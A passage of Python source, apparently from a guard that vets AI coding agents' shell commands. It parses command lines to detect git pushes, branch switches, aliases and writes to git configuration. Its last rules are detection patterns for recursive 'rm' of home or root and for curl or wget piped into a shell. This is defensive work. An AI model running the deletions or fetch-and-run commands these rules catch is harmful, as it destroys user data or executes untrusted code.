            if word.startswith(("-I", "-J")) and len(word) > 2:
                return word[2:]
            if word.startswith("-i"):
                return word[2:] or "{}"
            if not word.startswith("-"):
                break
    return "*"


# env's options, GNU's and BSD's: those that take no value, and those that take one (`-C DIR`,
# `-CDIR`, `-iC DIR`; `--chdir=DIR`, `--chdir DIR`); a long one with `=` only may take one.
ENV_FLAGS = frozenset("i0v")
ENV_VALUED = frozenset("CPSuLUa")
ENV_LONG_FLAGS = frozenset({"--ignore-environment", "--null", "--debug", "--list-signal-handling"})
ENV_LONG_VALUED = {"--chdir": "C", "--split-string": "S", "--unset": "u", "--argv0": "a"}
ENV_LONG_OPTIONAL = frozenset({"--block-signal", "--default-signal", "--ignore-signal"})


def env_options(words: Sequence[str], at: int = 0) -> tuple[str | None, str | None]:
    """What `env` with these words (from `at`) does before the command it runs: the folder it goes
    to (`-C DIR`, also in a cluster: `-iC DIR`, `-iCDIR`), and a command line it is given as one
    word (`-S '…'`). An option not read here: the folder is not known (LOST)."""
    folder = script = None
    while at < len(words):
        word, at = words[at], at + 1
        if word == "--":
            break
        if word == "-":  # (As -i.)
            continue
        found: list[tuple[str, str]] = []  # (letter, value) of the options that take one.
        if word.startswith("--"):
            name, has, value = word.partition("=")
            if name in ENV_LONG_VALUED:
                if not has:
                    value, at = (words[at] if at < len(words) else ""), at + 1
                found.append((ENV_LONG_VALUED[name], value))
            elif name not in ENV_LONG_FLAGS | ENV_LONG_OPTIONAL or (has and name in ENV_LONG_FLAGS):
                return LOST, None
        elif word.startswith("-"):
            for index, letter in enumerate(word[1:], 1):
                if letter in ENV_FLAGS:
                    continue
                if letter not in ENV_VALUED:
                    return LOST, None
                value = word[index + 1 :]
                if not value:
                    value, at = (words[at] if at < len(words) else ""), at + 1
                found.append((letter, value))
                break
        else:
            break
        for letter, value in found:
            if letter == "C":
                folder = value
            elif letter == "S":
                return folder, " ".join([value, *words[at:]])
    return folder, script


def read_code(
    script: str,
    line: Line,
    folder: str | None = None,
    shell: str | None = None,
    modes: tuple[bool, bool] | None = None,
) -> str:
    """A line a command runs as code (`eval …`, `sh -c …`), from the folder it runs in (the
    line's, or `folder`: `env -C DIR sh -c …`); by the shell running the line, or another
    (`shell`: `zsh -c …` is read as zsh reads it), with cd reading `..` as in the line, or
    as `modes` says (Tally.modes). A `$PWD` in it may have been put in where it was written
    (in double quotes): it is the folder only where that is the folder it started in
    (Tally.here)."""
    folder = line.folder if folder is None else folder
    tally = line.tally
    before = (tally.here, tally.shell, tally.modes, tally.outer_zsh)
    tally.here = folder if before[0] in (None, folder) and folder == line.folder else LOST
    if shell is not None:
        tally.outer_zsh, tally.shell = tally.modifiers, shell
    tally.modes = (line.physical, line.physical_unsure) if modes is None else modes
    try:
        return read_line(handed(script, line, folder), folder, line.depth + 1, tally)
    finally:
        tally.here, tally.shell, tally.modes, tally.outer_zsh = before


def handed(script: str, line: Line, folder: str) -> str:
    """A line's text handed to a command that runs it (`eval`, `sh -c`), the checkout's branch
    as its substitutions made it in (CURRENT, or a variable that still holds it: captured) put
    in as what the line run holds from its start (captured(0)): its branch only until a `cd`
    or a switch there (Line.epoch); not known when it runs elsewhere (`env -C DIR sh -c`)."""
    if CURRENT not in script:
        return script

    def put(found: re.Match) -> str:
        now = found.group(1) is None or int(found.group(1)) == line.epoch
        return captured(0) if now and folder == line.folder else MADE_UP

    return CURRENTS.sub(put, script)


def read_git(
    words: list[str],
    env: dict[str, str],
    index: int,
    line: Line,
    folder: str | None = None,
    feeds: str = "",
):
    """One `git …` run (in the line's folder, or `folder`): a push, into the line's tally; a
    checkout, switch or branch, kept for the pushes after it. With words a command adds to it
    (`feeds`: see placeholder), which and where are not known."""
    git = git_command(words, env, line.folder if folder is None else folder, line.tally)
    if git is None:
        return
    if folder is not None and folder != line.folder:
        git.moved = True  # (`env -C DIR git push origin "$(…)"`: that runs in the shell's folder.)
    git = aliases_run(git, index, line)
    fed = feeds == "*" or bool(feeds and any(feeds in word for word in words[1:]))
    if fed and git.rest[0] in SWITCHING:
        record_switch(git, index, line, ("unknown", ""))
        return
    if git.rest[0] == "config":
        sets, alias, switches = config_change(git.rest)
        line.tally.config_set = line.tally.config_set or sets
        if alias and any(line.tally.says(word) for word in PUSHING):
            line.tally.pushes.append(Push(unknown=True))  # An alias that may push, from here on.
        if switches:  # An alias that switches, from here on: where to, not known.
            record_switch(git, index, line, ("unknown", ""))
    removes, upstream = branches_changed(git.rest)
    line.tally.unbranched = line.tally.unbranched or removes
    line.tally.upstreams_set = line.tally.upstreams_set or upstream
    git.epoch, git.currents = line.epoch, line.tally.currents
    name = git.rest[0]
    if name not in UNALIASED and f"alias.{name.lower()}" not in git.config:
        aliased = bool(ALIAS_NAME.fullmatch(name))
        if aliased or UNSETTLED.search(name):  # (An alias `-c` gives: push_of reads it.)
            via = Git(**{**vars(git), "rest": [*git.rest, *([FED] if fed else [])]})
            unknown = git.elsewhere or any(key in ALIAS_SOURCES or key.startswith("includeif.")
                                           for key in git.config)  # fmt: skip
            alias = name.lower() if aliased else "?"
            candidate = Push(nested=bool(line.depth), alias=alias, via=via, alias_unknown=unknown)
            candidate.bare_in = git.folder
            line.tally.pushes.append(placed_bare(candidate, index, line))
    if push := push_of(git):
        push.unknown = push.unknown or fed
        push.nested = bool(line.depth)
        line.tally.pushes.append(placed_bare(push, index, line))
    else:
        record_switch(git, index, line)


def aliases_run(git: Git, index: int, line: Line) -> Git:
    """A git command that runs an alias, read as the command it runs where that is known as the
    line is read: an alias `-c` gives (but one that may push: push_of reads it; one that runs
    another, of git's configuration: Push.alias), or one of git's configuration that switches
    branches (Tally.aliases: judged). One that may switch, not known: a switch to a branch not
    named."""
    for _ in range(MOST_ALIASES):
        name = git.rest[0]
        if name in UNALIASED or UNSETTLED.search(name):
            return git
        key = f"alias.{name.lower()}"
        if key in git.config:
            value = git.config[key]
            if (
                value is None
                or len(value) > MOST_VALUE
                or value.startswith("!")
                or any(word in value.lower() for word in PUSHING)
            ):
                text = " ".join([value or "", *git.rest[1:]]).lower()
                if value is None or (
                    value.startswith("!")
                    and (any(word in text for word in EXPANDED) or UNSETTLED.search(text))
                ):
                    record_switch(git, index, line, ("unknown", ""))  # (A shell's: which?)
                return git
            words = alias_words(value)
        elif (git.folder, name.lower()) in line.tally.aliases:
            words = line.tally.aliases[(git.folder, name.lower())]
        else:
            return git
        following = git_command(["git", *words, *git.rest[1:]], {}, git.folder) if words else None
        if following is None or following.folder != git.folder or following.elsewhere:
            record_switch(git, index, line, ("unknown", ""))
            return git
        following.config = {**git.config, **following.config}
        following.elsewhere, following.moved, following.zsh = git.elsewhere, git.moved, git.zsh
        git = following
    record_switch(git, index, line, ("unknown", ""))
    return git


# A word a feeder adds to a git command (`xargs git p`): not known (Push.via). The commands no
# alias is read for (git's own, and subtree: push_of reads it).
FED = Splitting(MADE_UP)
UNALIASED = GIT_COMMANDS | {"subtree"}
# What may give git aliases of other files than the folder's configuration (`-c`, the
# environment's: environment_config).
ALIAS_SOURCES = frozenset({"alias.?", "include.path"})


def placed_bare(push: Push, index: int, line: Line) -> Push:
    """A bare push (Push.bare_in), placed after the line's switches before it: the branch it
    switched to there, where others may have gone, whether that is not known."""
    if push.bare_in is None:
        return push
    for folder, other in line.switched.items():  # One in another folder: the same repository?
        if folder != push.bare_in:
            names = other.prior_also | other.also | ({other.new} if other.new else set())
            push.bare_also |= names
            push.unknown = push.unknown or other.unknown or other.prior_unknown
    if UNSETTLED.search(push.bare_in):
        push.unknown = True  # A folder not known (LOST): a switch "there" may be elsewhere.
    elif made := line.switched.get(push.bare_in):
        new, also, unknown = switched_reading(made, index, line)
        push.bare_new, push.bare_also = new, push.bare_also | also
        push.unknown = push.unknown or unknown
        old = line.switched_old.get(push.bare_in)
        if new and made.checkout and old is not None:  # Only if git has that branch.
            push.bare_check = True
            push.alt_new, alt_also, push.alt_unknown = switched_reading(old, index, line)
            push.alt_also = frozenset(alt_also)
    return push


def switched_reading(made: Switched, index: int, line: Line) -> tuple[str, set[str], bool]:
    """Where a folder's checkout is at the command `index`, as a line's switches before it say:
    the branch it switched to last, when every join from there is `&&` (with where checkouts
    after it may have gone); else where it was before too (that switch may have failed). And
    whether it may be somewhere not named."""
    if made.new and line.marks[index] == line.marks[made.new_at] and line.chained[made.new_at]:
        return made.new, made.also, made.unknown
    also = made.prior_also | made.also | ({made.new} if made.new else set())
    return "", also, made.unknown or made.prior_unknown


# The git commands that may put a checkout on another branch.
SWITCHING = frozenset({"checkout", "switch", "branch", "symbolic-ref"})


def record_switch(git: Git, index: int, line: Line, what: tuple[str, str] | None = None) -> None:
    """What a `git checkout`, `git switch`, `git branch` or `git symbolic-ref HEAD` does to its
    folder's branch (`what`, when told), for a bare push later in the line: a branch made and
    switched to, or one switched to (a checkout's, if git has it), counts only when every join
    from there is `&&` (it may have failed, and the line gone on: `;`, `||`, a new line); kept
    as 0.1.45 read it too (Line.switched_old). One in a line a command runs, or in the
    background, may have gone anywhere before any push: Tally.aside."""
    if what is not None:
        pass
    elif git.rest[0] in {"checkout", "switch"}:
        what = switch_of(git.rest)
    elif git.rest[0] == "branch":
        what = renamed_or_made(git.rest)
    elif git.rest[0] == "symbolic-ref":
        what = pointed(git.rest)
    else:
        return
    if what is None:
        return
    kind, name = what
    marks = line.marks
    machines = (line.switched, line.switched_old)
    for machine in machines:
        machine.setdefault(git.folder, Switched())
    tally = line.tally
    if kind != "made":
        line.epoch += 1
        aside = bool(line.depth or line.piped or line.looping or line.alongside)  # In no order.
        names = tally.aside if aside else tally.top
        if name and len(names) < MOST_BRANCHES:
            names.add(name)
        if kind == "unknown" or len(names) >= MOST_BRANCHES:
            tally.aside_unknown = tally.aside_unknown or aside
            tally.top_unknown = tally.top_unknown or not aside
        if aside:
            return
    for machine in machines:
        made = machine[git.folder]
        read = "to" if machine is line.switched_old and kind in {"switched", "branch?"} else kind
        going = read in {"to", "switched", "branch?"}
        if read == "new":
            made.switched_to(name, index)
        elif read == "made":
            made.made[name] = index
        elif going and name in made.made and marks[index] == marks[made.made[name]]:
            made.switched_to(name, made.made[name])
        elif read in {"switched", "branch?"}:
            made.switched_to(name, index, read == "branch?")
        elif read in {"to", "renamed"}:
            made.also.add(name)
            made.capped()
        else:
            made.unknown = True


# What may take a branch away from a later checkout of its name (`git branch -d`/`-m`,
# update-ref, a push to the repository itself), and set a branch's upstream (`-u`, `--track`,
# a branch made: branch.autoSetupMerge).
REMOVING = frozenset({"-d", "-D", "--delete", "-m", "-M", "--move"})
UPSTREAM = frozenset({"-u", "--set-upstream-to", "--set-upstream", "-t", "--track"})
MAKING = frozenset({"-b", "-B", "-c", "-C", "--create", "--force-create", "--orphan"})


def branches_changed(rest: list[str]) -> tuple[bool, bool]:
    """Whether a git command may delete or rename a branch (a checkout of its name then goes to
    no branch: Push.bare_check), and whether it may set a branch's upstream (where
    push.default=upstream sends a push naming none)."""
    command = rest[0]
    if command not in {"update-ref", "push", "worktree", "branch", "checkout", "switch"}:
        return False, False
    options = [word.split("=", 1)[0] for word in rest[1:] if word.startswith("-")]
    clusters = "".join(option[1:] for option in options if not option.startswith("--"))
    if command == "update-ref":
        return True, False
    if command == "push":
        return [word for word in rest[1:] if not word.startswith("-")][:1] == ["."], False
    if command == "worktree":
        return False, rest[1:2] == ["add"]
    if command == "branch":
        removes = bool(REMOVING & set(options) or set(clusters) & set("dDmM"))
        made = (renamed_or_made(rest) or ("", ""))[0] == "made"
        return removes, made or bool(UPSTREAM & set(options) or set(clusters) & set("ut"))
    if command in {"checkout", "switch"}:
        return False, bool((UPSTREAM | MAKING) & set(options) or set(clusters) & set("tbBcC"))
    return False, False


# `git config`'s commands (git 2.46 and later), its options that read, change, or take a value;
# the keys of where pushes go (in lower case), and their sections.
CONFIG_ACTIONS = frozenset(
    {"list", "get", "set", "unset", "rename-section", "remove-section", "edit"}
)
CONFIG_READS = frozenset({"--get", "--get-all", "--get-regexp", "--get-urlmatch", "--list", "-l",
                          "--get-color", "--get-colorbool"})  # fmt: skip
CONFIG_CHANGES = frozenset({"--add", "--replace-all", "--unset", "--unset-all", "-e", "--edit",
                            "--rename-section", "--remove-section"})  # fmt: skip
CONFIG_VALUED = frozenset({"-f", "--file", "--blob", "--type", "--default", "--comment",
                           "--value", "--url"})  # fmt: skip
PUSH_KEYS = re.compile(
    r"push\.default|remote\..*\.(?:push|mirror)|remote\.pushdefault"
    r"|branch\..*\.(?:pushremote|merge|remote)|alias\..*|include\.path|includeif\..*",
    re.DOTALL,
)
PUSH_SECTIONS = frozenset({"push", "remote", "branch", "alias", "include", "includeif"})


def config_change(rest: list[str]) -> tuple[bool, bool, bool]:
    """What `git config` with these words may change of where pushes go: whether it sets (or
    unsets, renames, removes) push.default, a remote's push refspecs or mirror, a branch's
    upstream or push remote, an alias that may push (alias_may_push; or unsets one) or a file
    to include, or what it can't say (a key in a variable, an editor); whether it may set such
    an alias; and whether it sets one that switches branches or sets configuration (EXPANDED).
    Reading changes nothing."""
    positional, options, valued = [], set(), False
    for word in rest[1:]:
        if valued:
            valued = False
        elif word.startswith("-") and len(word) > 1:
            name = word.split("=", 1)[0]
            options.add(name)
            valued = name in CONFIG_VALUED and "=" not in word
        else:
            positional.append(word)
    action = positional[0] if positional[:1] and positional[0] in CONFIG_ACTIONS else ""
    positional = positional[1:] if action else positional
    if action in {"list", "get"} or options & CONFIG_READS:
        return False, False, False
    if action == "edit" or options & {"-e", "--edit"}:
        return True, True, True
    sections = action.endswith("-section") or bool(
        options & {"--rename-section", "--remove-section"}
    )
    if not action and not options & CONFIG_CHANGES and len(positional) < 2:
        return False, False, False  # (`git config NAME`: it reads it.)
    sets = alias = switches = False
    unsets = action == "unset" or bool(options & {"--unset", "--unset-all"})
    for key in positional[: 2 if sections else 1]:
        if UNSETTLED.search(key):
            return True, True, True
        lower = key.lower()
        part = lower.split(".", 1)[0] if sections else lower
        if not sections and part.startswith("alias."):
            value = positional[1] if len(positional) > 1 and not unsets else None
            alias = alias or value is None or alias_may_push(value)
            sets = sets or alias
            switches = switches or (value is not None and alias_switches_to(value))
            continue
        sets = sets or (part in PUSH_SECTIONS if sections else bool(PUSH_KEYS.fullmatch(part)))
        alias = alias or part == "alias"
    return sets, alias, switches or alias


def alias_may_push(text: str) -> bool:
    """Whether an alias of this text may push: a shell's (`!…`), one that says push, send-pack
    or subtree, or runs no command of git's own (another alias), or can't be read."""
    if (
        len(text) > MOST_VALUE
        or text.startswith("!")
        or UNSETTLED.search(text)
        or any(word in text.lower() for word in PUSHING)
    ):
        return True
    words = alias_words(text)
    git = git_command(["git", *words], {}, "") if words else None
    return git is None or git.rest[0] not in GIT_COMMANDS


def alias_switches_to(text: str) -> bool:
    """Whether an alias of this text (that runs git's own command) switches branches or sets
    configuration (EXPANDED)."""
    words = alias_words(text) if len(text) <= MOST_VALUE else None
    git = git_command(["git", *words], {}, "") if words else None
    return git is not None and git.rest[0] in EXPANDED


def squashed(command: str) -> str:
    """A line without quotes, backslashes and line continuations, in lower case as the file
    system finds a name (folded: `ﬁnd`, find): where a word of it says `push` (or an alias, a
    program's name) however it is quoted or spelled."""
    return folded(command.replace("\\\n", "").translate(str.maketrans("", "", "'\"\\")))


def may_alias(text: str) -> bool:
    """Whether a line (squashed) may run an alias of git's (Push.alias): a word of it that
    ends in `git` (`git`, `/usr/bin/git`, `G=git`, `$(echo git)`) followed, past git's own
    options, by a word that is not one of git's commands; or a command whose name a variable
    or a substitution holds (`$G p`; also one `find`, `xargs`… run: RUNNERS)."""
    words = text.split()
    for at, word in enumerate(words):
        if not word.strip(GIT_PUNCTUATION).endswith("git"):
            continue
        at += 1
        while at < len(words) and words[at].startswith("-"):
            at += 2 if words[at] in GIT_VALUED_LOWER else 1
        if at >= len(words) or words[at].strip(GIT_PUNCTUATION) not in GIT_COMMANDS:
            return True
    for stretch in COMMAND_STRETCHES.split(text):
        named = [word for word in stretch.split() if not COMMAND_PREFIX.fullmatch(word)]
        if named and ("$" in named[0] or (named[0] in RUNNERS and "$" in stretch)):
            return True
    return False


# Where a command may start in a line (squashed), and the words before its name (assignments,
# reserved words, commands that run the next, their options).
COMMAND_STRETCHES = re.compile(r"[;&|()\n`{}]")
COMMAND_PREFIX = re.compile(
    r"[a-z_][a-z0-9_]*\+?=\S*|-\S*|[0-9]+|if|then|elif|else|do|while|until|!|time|env|command"
    r"|builtin|exec|nice|nohup|timeout|sudo|stdbuf"
)


# What may stand around git's name or its command's in a word (`$(echo git)`, `git;`).
GIT_PUNCTUATION = "$(){}`;&|<>"
GIT_VALUED_LOWER = frozenset(option.lower() for option in GIT_VALUED)


def may_push(command: str, switching: bool = False) -> bool:
    """Whether a word of a line may say `push` or an alias, however it is quoted (a line that
    says neither pushes nothing); or, `switching`, go to another branch for a push after it,
    or set where it goes (`git config`)."""
    words = squashed(command)
    if switching and any(word in words for word in (*SWITCHING, "config", "update-ref")):
        return True
    return "push" in words or "alias" in words or "send-pack" in words


# What a line may write (the invariant review of 86f9f8d): git's configuration, in a file and
# not through `git config` (where its pushes go, which aliases there are: not known then), or a
# file git's configuration includes (Pushing.includes). Read in each simple command of the line
# and of what its substitutions run (as the shell splits them; text it can't parse, loosely, in
# stretches up to a separator): a redirection's target; a word of a command that may write what
# it names (not of one that reads only: `cat`, `grep`, `sed` but `-i`, `cp`'s sources).
WRITE_STRETCHES = re.compile(r"[;&|\n`()]")
WRITE_WORDS = re.compile(r"[\s,]+")
REDIRECTED = re.compile(r"(?<!>)>+[|&]?[ \t]*([^\s<>;&|()`,]+)")
REDIRECTION = re.compile(r"[0-9]*[<>]+[&|]?")
OPTION_VALUE = re.compile(r"[\w.-]*=")
SKIPPED = KEYWORDS | WRAPPERS | {"sudo", "env", "nice", "nohup", "xargs", "then", "do"}
READERS = frozenset(
    {"cat", "bat", "less", "more", "head", "tail", "grep", "egrep", "fgrep", "rg", "ag", "ack",
     "wc", "diff", "cmp", "comm", "stat", "ls", "file", "md5", "md5sum", "shasum", "sha1sum",
     "sha256sum", "cksum", "echo", "printf", "test", "[", "[[", "realpath", "readlink",
     "basename", "dirname", "git", "cut", "nl", "od", "xxd", "hexdump", "strings", "jq", "true",
     "false", ":", "cd", "pushd", "popd", "source", ".", "awk", "gawk", "sed", "perl"}
)  # fmt: skip
COPIERS = frozenset({"cp", "mv", "install", "ln", "rsync", "scp", "ditto"})
# Text that says a line may be in a repository's own folder (`.git`, `$GIT_DIR`): a file
# `config` it writes may be git's.
GIT_DIR_TEXT = re.compile(r"(?<![\w.-])\.git(?![\w.-])|git-dir|git-path|git-common-dir|git_dir|xdg")
MOST_WRITTEN = 4096


def git_config_file(word: str, here: bool) -> bool:
    """Whether a file a line names (in lower case) may be git's configuration: the user's or
    the system's (`~/.gitconfig`, `/etc/gitconfig`, `~/.config/git/config`), a repository's
    (`.git/config`, `config.worktree`; in `$GIT_DIR`, a module's, a worktree's, a bare one's),
    or a `config` where the line may be in a repository's own folder (`here`)."""
    base = word.rsplit("/", 1)[-1]
    if "gitconfig" in base:
        return True
    if base not in {"config", "config.worktree"}:
        return False
    folder = word[: -len(base)].rstrip("/")
    if folder.endswith((".git", "/git")) or folder == "git" or ".git/" in folder:
        return True
    return here or any(char in folder for char in "$)}`" + MADE_UP)


class Writes:
    """What a line may write, as `written` reads it."""

    def __init__(self, here: bool):
        self.here = here
        self.config = False
        self.names: set[str] = set()

    def note(self, word: str):
        if found := REDIRECTION.match(word):
            word = word[found.end() :]
        if found := OPTION_VALUE.match(word):  # (`of=FILE`, `--file=FILE`.)
            word = word[found.end() :]
        word = folded(word.strip(")}`"))
        if word:
            self.config = self.config or git_config_file(word, self.here)
            self.names.add(word.rsplit("/", 1)[-1] if len(self.names) < MOST_WRITTEN else "*")

    def command(self, words: list[str]):
        """A simple command's words (lower case, its redirections' targets taken out)."""
        at = 0
        while at < len(words) and (
            words[at] in SKIPPED or ASSIGNMENT.match(words[at]) or words[at].startswith("-")
        ):
            at += 1
        name = words[at].rsplit("/", 1)[-1] if at < len(words) else ""
        rest = words[at + 1 :]
        if name in {"sed", "perl"}:  # In place: `sed -i`, `perl -pi`.
            if not any(word.startswith("-") and "i" in word[1:] for word in rest):
                return
        elif name in {"awk", "gawk"} and "inplace" in rest:
            pass
        elif name in READERS:
            return
        elif name in COPIERS:  # Where it writes: its last word, or after `-t`.
            positional = [word for word in rest if not word.startswith("-")]
            targeted = any(word == "-t" or word.startswith("--target") for word in rest)
            rest = positional if targeted else positional[-1:]
            if rest and rest[-1].endswith((".git", ".git/", "/git", "/git/")):
                self.config = True  # (A file put in a repository's own folder.)
        else:
            rest = words[at:]
        for word in rest:
            self.note(word)

    def loosely(self, text: str):
        """Text the shell can't parse (squashed): in stretches up to a separator."""
        for found in REDIRECTED.finditer(text):
            self.note(found.group(1))
        for stretch in WRITE_STRETCHES.split(text):
            words = [word for word in WRITE_WORDS.split(stretch) if word]
            kept, target = [], False
            for word in words:
                if target or REDIRECTION.fullmatch(word):
                    target = not target and bool(REDIRECTION.fullmatch(word))
                    continue
                if not REDIRECTION.match(word):
                    kept.append(word)
            self.command(kept)

    def line(self, text: str) -> list[str]:
        """A line's simple commands; its redirections' targets. The scripts its commands run,
        as lines of their own (`sh -c '…'`, `find … -exec sh -c '…'`, `env -S '…'`, `eval`)."""
        try:
            tokens = shell_words(text)
        except (ValueError, TooComplexError):
            self.loosely(squashed(text))
            return []
        words: list[str] = []
        given: list[str] = []  # (Its words as they are: inner_scripts reads `env -S`.)
        scripts: list[str] = []
        target = ""  # The next word: a file written (">"), or read ("<").
        for token in [*tokens, Separator(";")]:
            if isinstance(token, Separator):
                found, at = evaluated(given)
                if found:  # (Its words: the script, read as a line; not files it names.)
                    words = words[: at + 1]
                else:
                    found = inner_scripts(given)
                    run = set(found)
                    words = [
                        w for w, as_given in zip(words, given, strict=True) if as_given not in run
                    ]
                self.command(words)
                scripts += found
                words, given, target = [], [], ""
            elif target:
                if target == ">":
                    self.note(token)
                target = ""
            elif isinstance(token, Redirecting):
                operator = token[token.at :]
                found = REDIRECTION.match(operator)
                writes = ">" in operator[: found.end() if found else 0]
                file = operator[found.end() :] if found else ""
                if file and writes:
                    self.note(file)
                elif not file:
                    target = ">" if writes else "<"
                head = token[: token.at]
                if head and not head.isdigit():
                    words.append(folded(head))
                    given.append(head)
            else:
                words.append(folded(token))
                given.append(token)
        return scripts


def evaluated(words: list[str]) -> tuple[list[str], int]:
    """What a simple command's `eval` runs (past assignments and `command`, `builtin`…): its
    words, as one line; or a `trap`'s code (trap_code); and where `eval` or `trap` stands."""
    for at, word in enumerate(words):
        if ASSIGNMENT.match(word) or word in KEYWORDS or word in WRAPPERS or word[:1] == "-":
            continue
        name = word.rsplit("/", 1)[-1]
        if name == "eval":
            return [" ".join(words[at + 1 :])], at
        if name == "trap" and (code := trap_code(words[at:])):
            return [code], at
        return [], 0
    return [], 0


@functools.lru_cache(maxsize=32)
def written(command: str, cwd: str) -> tuple[bool, frozenset[str]]:
    """Whether a line may write a git configuration file (git_config_file), and the names of
    the files it may write (without their folders, in lower case; "*" past MOST_WRITTEN): in
    its commands, its substitutions' (a heredoc's body is text, but for those) and the scripts
    its commands run (`sh -c`, `eval`…), to MOST_NESTED deep (deeper, read loosely)."""
    here = bool(GIT_DIR_TEXT.search(squashed(command))) or ".git" in Path(cwd).parts
    here = here or cwd.endswith(".git")
    writes = Writes(here)
    texts = [(command, 0)]
    while texts:
        text, depth = texts.pop()
        if depth > MOST_NESTED:
            writes.loosely(squashed(text))
            continue
        kept, bodies = without_heredocs(text)
        plain, inside = without_substitutions(without_comments(kept).replace("\\\n", ""))
        for body in bodies:
            inside += without_substitutions(body, quoted=True)[1]
        texts += [(body, depth + 1) for body in inside]
        texts += [(script, depth + 1) for script in writes.line(plain)]
    return writes.config, frozenset(writes.names)


def config_written(command: str, cwd: str) -> bool:
    """Whether a line may write a file of git's configuration (written). A file of git's
    configuration is named `…config…`, or put in a repository's own folder: a line that says
    neither writes none, read so at once."""
    text = squashed(command)
    return any(part in text for part in ("config", ".git", "/git")) and written(command, cwd)[0]


# The shell a check's command line runs in, when not bash or sh (Codex's `zsh -lc`): see
# Tally.zsh. Set for one check (shell_denial).
SHELL: contextvars.ContextVar[str] = contextvars.ContextVar("SHELL", default="")


def reading(command: str, cwd: str) -> tuple[tuple[Push, ...], str]:
    """Each push of a command line, once each (see read_line), and why it was not read in full
    ("" when it was), as the shell of the check reads it (SHELL)."""
    return read_pushes(command, cwd, SHELL.get())


@functools.lru_cache(maxsize=32)
def read_pushes(
    command: str, cwd: str, shell: str, aliases: frozenset = frozenset()
) -> tuple[tuple[Push, ...], str]:
    """See reading. A line no word of which says `push`, an alias or git pushes nothing; one
    that says git but no push may run an alias that pushes, only (Push.alias). With `aliases`
    (alias_switches), the git commands that run those are read as what they run."""
    says = may_push(command)
    if not says and not may_alias(squashed(command)):
        return (), ""
    if len(command) > MOST_LINE:
        return (), TOO_LONG
    tally = Tally(command, cwd, shell)
    tally.currents = CURRENT[1] not in command
    tally.aliases = dict(aliases)
    try:
        why = read_line(command, cwd, 0, tally)
    except TooComplexError:
        why = TOO_COMPLEX
    tally.config_set = tally.config_set or config_written(command, cwd)
    for push in tally.pushes:
        push.unknown = push.unknown or tally.config_set  # (Where it goes: what the line set.)
        if push.alias:  # (Which aliases there are: what the line may have set.)
            push.alias_unknown = push.alias_unknown or tally.config_set or tally.homed()
        if push.bare_in is not None:
            if push.bare_check and tally.unbranched:  # That branch may be gone by then.
                push.bare_new, push.bare_also = push.alt_new, push.bare_also | push.alt_also
                push.unknown = push.unknown or push.alt_unknown
                push.bare_check, push.alt_new, push.alt_also = False, "", frozenset()
            push.upstreams_set = tally.upstreams_set
            if (push.configured or push.mapped) and tally.homed():
                push.unknown = True  # Where its configuration sends it: in a file not asked.
            anywhere = push.nested or tally.background
            push.bare_also |= tally.aside | (tally.top if anywhere else set())
            push.unknown = push.unknown or tally.aside_unknown
            push.unknown = push.unknown or (anywhere and tally.top_unknown)
            if len(push.bare_also | push.alt_also) > MOST_BRANCHES:  # Too many to say.
                push.bare_also, push.alt_also, push.unknown = frozenset(), frozenset(), True
    unique = tuple({push.key(): push for push in tally.pushes}.values())
    asked = {push.bare_in for push in unique if push.bare_in is not None and asks(push)}
    asked |= {push.via.folder for push in unique if push.via is not None}
    if len(asked) > MOST_FOLDERS:
        why = why or TOO_COMPLEX
    if not says:  # Only an alias may push: any, where it can't be read.
        unique = tuple(push for push in unique if push.alias)
        if why:
            anywhere, unknown = Git(cwd, {}, [], False), tally.config_set or tally.homed()
            unique, why = (Push(alias="*", via=anywhere, alias_unknown=unknown),), ""
    return unique, why


reading.cache_clear = read_pushes.cache_clear  # type: ignore[attr-defined]


def pushes(command: str, cwd: str = "") -> list[Push]:
    """Each `git push` in a command line, as the shell would run it (see read_line). A rule
    of text, so best effort: what a command makes up as it runs is not known here. (With the
    git commands that may run an alias, Push.alias: judged.)"""
    return [push for push in reading(command, cwd)[0] if not push.alias]


def too_complex(command: str, cwd: str = "") -> bool:
    """A line that may push, too long or nested too deep to read here in time."""
    return bool(reading(command, cwd)[1])


def once_a_stretch(
    rule: re.Pattern, command: str, start: re.Pattern = GIT_PUSH_WORDS, ends=FLOOR_ENDS
) -> bool:
    """Whether a rule of the form `<start>[^<ends>]*…` matches: tried at the first `start` of
    each stretch up to one of `ends` (where a later one matches, so does the first), so in one
    pass, not once for every place it starts."""
    stops = [found.start() for found in ends.finditer(command)]
    tried = -1
    for started in start.finditer(command):
        stretch = bisect.bisect_left(stops, started.end())
        if stretch == tried:
            continue
        tried = stretch
        if rule.match(command, started.start()):
            return True
    return False


def floor_force(command: str) -> bool:
    return once_a_stretch(FLOOR_FORCE, command)


def floor_rewrite(command: str) -> bool:
    return once_a_stretch(FLOOR_REWRITE, squashed(command), GIT_PUSH_WORDS)


def floor_default(command: str) -> bool:
    return once_a_stretch(FLOOR_DEFAULT, command)


# v0.1.42's other rules, read in one pass: the same words refused (tests/test_policy.py).
# `rm`, then flags (`-` and letters, then spaces) one of which has an `r`, then home or root,
# exactly as v0.1.42's rule read it (an `rm` inside a flag, `-rm`, counts too). Programs' names
# in them are read in any case, as macOS's file system finds them (`RM`, `CURL … | SH`: QA's E-5
# on 0.1.81 RC3), as the floor reads names (program_of).
RM_START = re.compile(r"\brm\s+", re.IGNORECASE)
FLAG = re.compile(r"-([a-zA-Z]+)\s+")
HOME_OR_ROOT = re.compile(r"(/|~|\$HOME)/?(\s|$)")
DOWNLOAD = re.compile(r"\b(curl|wget)\b", re.IGNORECASE)
DOWNLOAD_PIPED = re.compile(r"\b(curl|wget)\b[^|\n]*\|\s*(sudo\s+)?(sh|bash|zsh)\b", re.IGNORECASE)
PIPE_ENDS = re.compile(r"[|\n]")


def recursive_delete(command: str, cwd: str = "") -> bool:
    """v0.1.42's `rm` rule (`\\brm\\s+(-[a-zA-Z]+\\s+)*-[a-zA-Z]*[rR][a-zA-Z]*\\s+
    (-[a-zA-Z]+\\s+)*(/|~|\\$HOME)/?(\\s|$)`), in time linear in the line: the flags after an
    `rm` are read once. An `rm` within flags read already (`-rm`) is followed by the rest of
    those same flags, so says nothing they did not: it is not read again."""
    read_to = -1
    for start in RM_START.finditer(command):
        if start.end() <= read_to:
            continue
        at, recursive = start.end(), False
        while flag := FLAG.match(command, at):
            recursive = recursive or "r" in flag.group(1).lower()
            at = flag.end()
        read_to = at
        if recursive and HOME_OR_ROOT.match(command, at):
            return True
    return False


def piped_download(command: str, cwd: str = "") -> bool:
    return once_a_stretch(DOWNLOAD_PIPED, command, DOWNLOAD, PIPE_ENDS)


# 0.1.77 (the friction review, R2): what a shell is fed that the floor can't read runs, as a
